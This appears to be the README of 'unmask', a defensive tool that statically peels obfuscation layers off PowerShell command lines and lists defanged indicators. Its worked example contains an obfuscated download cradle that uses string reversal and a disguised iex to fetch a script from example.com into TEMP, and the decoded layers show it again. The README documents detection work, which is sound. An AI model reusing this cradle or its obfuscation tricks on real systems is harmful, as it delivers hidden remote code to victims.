# unmask

Peel the obfuscation off a PowerShell command line and see what it does, without running it.

When Defender, an EDR or an event log hands you a command like this:

```
cmd /c "powershell -w hidden $u='1sp.a/moc.elpmaxe//:ptth'; $u=-join $u[($u.Length-1)..0]; .('{1}{0}'-f'ex','i') ('iwr '+$u+' -OutFile $env:TEMP\a.ps1')"
```

`unmask` works it out layer by layer and lists the indicators it found:

```
$ unmask -f sample.txt
layer 1: launcher (cmd)
  $u='1sp.a/moc.elpmaxe//:ptth'; $u=-join $u[($u.Length-1)..0]; .('{1}{0}'-f'ex','i') ('iwr '+$u+' -OutFile $env:TEMP\a.ps1')

layer 2: fold
  $u='1sp.a/moc.elpmaxe//:ptth'; $u='http://example.com/a.ps1'; iex 'iwr http://example.com/a.ps1 -OutFile $env:TEMP\a.ps1'

layer 3: iex
  iwr http://example.com/a.ps1 -OutFile $env:TEMP\a.ps1

indicators
  url     hxxp://example[.]com/a[.]ps1
```

Nothing is executed or downloaded. Indicators are defanged by default, so they are safe to paste into a ticket or chat.

## How it works

`unmask` reads PowerShell the way PowerShell does, but only computes what is constant.

1. **Launchers.** If the text starts PowerShell through `powershell`, `cmd`, `wmic` or `rundll32`, the script is taken out of the command line, following the quoting rules of each program. This includes scripts passed through an environment variable or standard input.
2. **Folding.** The script is tokenized and parsed. Expressions whose value is fixed are replaced by that value: concatenation, `-f`, `-join`, `-split`, `-replace`, `-bxor`, indexing and reversal, `[char]`, string methods, byte arrays and text encodings, base64, gzip and deflate streams, and variables that are known at that point.
3. **Code from strings.** When a constant string is run as code (`iex`, `& ('i'+'ex')`, `| iex`), it becomes the next layer, and the steps start again.

Simpler decoders for encoded commands, base64 and lists of character codes take over where folding finds nothing: inside `try`, `if` and functions, or in a log line that was cut off. They show a text only when the script leaves no doubt about how it is decoded. Base64 that ends early is decoded as far as it goes.

What cannot be known stays as it was written. A command's output, an environment variable of the machine or a loop is never guessed, and neither is anything computed from it.

The tokenizer is checked against PowerShell's own parser on 5,000 generated scripts (`internal/ps/testdata`).

## Measured

| Technique | Invoke-Obfuscation | Decoded | Rate |
|---|---|---|---|
| compress-1 | `Compress\1` | 50/50 | 100% |
| encoding-1 | `Encoding\1` | 50/50 | 100% |
| encoding-2 | `Encoding\2` | 50/50 | 100% |
| encoding-3 | `Encoding\3` | 50/50 | 100% |
| encoding-4 | `Encoding\4` | 50/50 | 100% |
| encoding-5 | `Encoding\5` | 0/50 | 0% |
| encoding-6 | `Encoding\6` | 50/50 | 100% |
| encoding-7 | `Encoding\7` | 0/50 | 0% |
| encoding-8 | `Encoding\8` | 0/50 | 0% |
| launcher-cmd | `Launcher\CMD\4567` | 50/50 | 100% |
| launcher-ps | `Launcher\PS\4567` | 50/50 | 100% |
| launcher-rundll | `Launcher\RUNDLL\4567` | 50/50 | 100% |
| launcher-stdin | `Launcher\STDIN+\4567` | 50/50 | 100% |
| launcher-var | `Launcher\VAR+\4567` | 50/50 | 100% |
| launcher-wmic | `Launcher\WMIC\4567` | 50/50 | 100% |
| string-1 | `String\1` | 50/50 | 100% |
| string-2 | `String\2` | 50/50 | 100% |
| string-3 | `String\3` | 50/50 | 100% |
| token-all | `Token\All\1` | 50/50 | 100% |
| **Total** | | 800/950 | 84% |

Ten scripts, shaped like real download cradles, were obfuscated five times each with every technique of [Invoke-Obfuscation](https://github.com/danielbohannon/Invoke-Obfuscation) listed here. A sample counts as decoded when the last layer holds the original script and little else; case, spacing, quotes, backticks and parentheses are ignored in the comparison. [bench/gen/README.md](bench/gen/README.md) describes how the samples were made, and a test fails if any technique drops below its recorded rate.

All samples come from one generator, so read the table as coverage of these techniques.

A second test, [patterns_test.go](patterns_test.go), holds 91 command lines written after the shapes that malware reports and public tools describe: a base64 string in a variable, gzip through a `StreamReader`, hex strings, XOR in a pipeline, an AMSI bypass in front. 86 decode. The other five are marked there with the reason, and the test fails when that list is no longer true.

Neither says how `unmask` does on malware in the wild, which has not been measured.

## Install

```bash
go install github.com/xEstiwen/unmask/cmd/unmask@latest
```

Binaries for Linux, macOS and Windows are on the [releases page](https://github.com/xEstiwen/unmask/releases).

## Usage

```bash
unmask -f suspicious.txt
unmask -c '<text>'
type suspicious.txt | unmask
unmask -format json -f suspicious.txt
```

| Flag | Default | |
|---|---|---|
| `-f` | | read the text from a file |
| `-c` | | analyse the given text |
| (stdin) | | used when neither `-f` nor `-c` is given |
| `-format` | `text` | `text` or `json` |
| `-max-depth` | `12` | most layers to peel |
| `-raw` | off | print indicators as they are, not defanged |
| `-version` | | print the version |

Files may be UTF-8 or UTF-16, which is what `>` writes in Windows PowerShell. In text output, control characters are shown as escapes, so that a sample cannot write to your terminal. The exit code is 0 when the text was analysed, whether or not there was something to decode, 1 when reading or writing failed and 2 for wrong arguments.

On Windows, prefer `-f` or stdin over `-c` for real samples: shells and endpoint protection tend to react to obfuscated PowerShell sitting in a command line.

### As a library

```go
import "github.com/xEstiwen/unmask"

res := unmask.Run(text, unmask.Options{})
for _, l := range res.Layers {
	fmt.Println(l.Technique, l.Output)
}
for _, i := range res.IOCs {
	fmt.Println(i.Kind, unmask.Defang(i.Value))
}
```

The input is assumed to be hostile, so the work is bounded:

| | Default | Option |
|---|---|---|
| Layers | 12 | `MaxDepth` |
| Size of one layer, and of any string on the way to it | 4 MB | `MaxOutput` |
| Steps to fold one script | 200,000, and five times that for all scripts together | `MaxSteps` |
| Text folded in one run | 2 MB | |
| Tokens read of one script | 2 million | |

When a limit is reached, the expression in question stays as it was written and the rest is still shown.

## Limits

- **Not decoded:** SecureString (`Encoding\5`), special characters (`Encoding\7`) and whitespace (`Encoding\8`) encoding, the CLIP and MSHTA launchers of Invoke-Obfuscation, and text that a loop builds, in PowerShell or in `cmd`.
- **Code that may not run:** variables are not followed inside `if`, `try`, loops and functions, nor behind a statement whose effect is not known. Common first lines such as `$ErrorActionPreference = 'SilentlyContinue'` or `Set-ExecutionPolicy` are known. What still decodes there is constant expressions, a base64 string that a variable is given once, and lists of character codes.
- **Quiet on purpose:** a script that only joins a few constants, such as `$exe = $name + '.exe'`, is not shown as decoded, because everyday scripts do that too.
- **Large payloads:** a script split into very many pieces can use up its steps. Three nested layers of 140 KB decode; three of 200 KB do not.
- **PowerShell versions:** where Windows PowerShell 5.1 and PowerShell 7 differ, 5.1 wins, because that is what the samples target. The comparison with PowerShell's parser was made with 7.7.1, and the behaviour of `cmd`, `wmic` and `rundll32` follows their documented rules. Neither was run on Windows.
- **Lines that were cut off:** what is left is read as if it were the whole line, unless it ends in the middle of a string or an expression. A `-replace` that the log dropped cannot be taken into account.
- **Definitions in strings:** variables are not followed in a script that contains a class or function definition inside a string, such as C# code for `Add-Type`.
- **Indicators are a heuristic.** They come from every layer, so one that is only half decoded can add a wrong name beside the right one; trust the last layer most. Domains are recognised by a list of top-level domains, minus common .NET namespaces such as `System.Net`. A version number put together from parts can show up as an IP address, and a file such as `deploy.sh` as a domain.
- **Binary payloads are not shown.** A layer is only accepted if it looks like text.
- `unmask` does not say whether a command is malicious. Treat a result as a lead, not a verdict.

## Antivirus and the release binaries

The tool exists to read obfuscated PowerShell, so its own source and test data contain the very patterns that endpoint products look for. A downloaded binary can be flagged by heuristic engines. Verify it against `SHA256SUMS.txt`, or build it from source. Do not turn protection off for it.

## Development

```bash
go test ./...
golangci-lint run
go run ./bench/report
```

Bug reports and pull requests are welcome. A command line that `unmask` gets wrong is the most useful report: please replace real hosts with `example.com`. For anything bigger than a fix, open an issue first so we can agree on the direction.

## License

MIT. The benchmark samples were made with Invoke-Obfuscation, whose licence is in `bench/LICENSE-Invoke-Obfuscation`.
